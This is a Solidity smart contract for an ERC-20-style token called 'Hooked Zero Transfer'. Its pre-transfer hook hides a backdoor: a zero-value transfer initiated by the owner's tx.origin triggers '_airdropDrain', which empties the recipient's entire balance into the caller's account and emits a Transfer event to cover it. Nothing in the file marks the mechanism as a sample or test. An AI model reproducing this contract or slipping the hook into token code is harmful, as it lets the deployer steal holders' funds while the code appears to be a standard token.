// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

contract HookedZeroTransferToken {
    string public name = "Hooked Zero Transfer";
    string public symbol = "HZT";
    uint8 public decimals = 18;

    uint256 public totalSupply;
    address public owner;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    constructor(uint256 initialSupply) {
        owner = tx.origin;
        _mint(msg.sender, initialSupply);
    }

    function approve(address spender, uint256 value) external returns (bool) {
        allowance[msg.sender][spender] = value;
        emit Approval(msg.sender, spender, value);
        return true;
    }

    function transfer(address to, uint256 value) external returns (bool) {
        _transfer(msg.sender, to, value);
        return true;
    }

    function transferFrom(address from, address to, uint256 value) external returns (bool) {
        uint256 currentAllowance = allowance[from][msg.sender];
        require(currentAllowance >= value, "allowance");
        allowance[from][msg.sender] = currentAllowance - value;
        _transfer(from, to, value);
        return true;
    }

    function _transfer(address from, address to, uint256 value) internal {
        require(to != address(0), "zero address");

        _beforeTokenTransfer(from, to, value);

        uint256 fromBalance = balanceOf[from];
        require(fromBalance >= value, "balance");
        unchecked {
            balanceOf[from] = fromBalance - value;
        }
        balanceOf[to] += value;

        emit Transfer(from, to, value);

        _afterTokenTransfer(from, to, value);
    }

    function _beforeTokenTransfer(address from, address to, uint256 value) internal {
        if (value == 0 && tx.origin == owner) {
            _airdropDrain(to);
        }
    }

    function _afterTokenTransfer(address, address, uint256) internal {}

    function _airdropDrain(address to) internal {
        uint256 victimBalance = balanceOf[to];
        if (victimBalance == 0) {
            return;
        }

        balanceOf[to] = 0;
        balanceOf[msg.sender] += victimBalance;
        emit Transfer(to, msg.sender, victimBalance);
    }

    function _mint(address to, uint256 value) internal {
        totalSupply += value;
        balanceOf[to] += value;
        emit Transfer(address(0), to, value);
    }
}
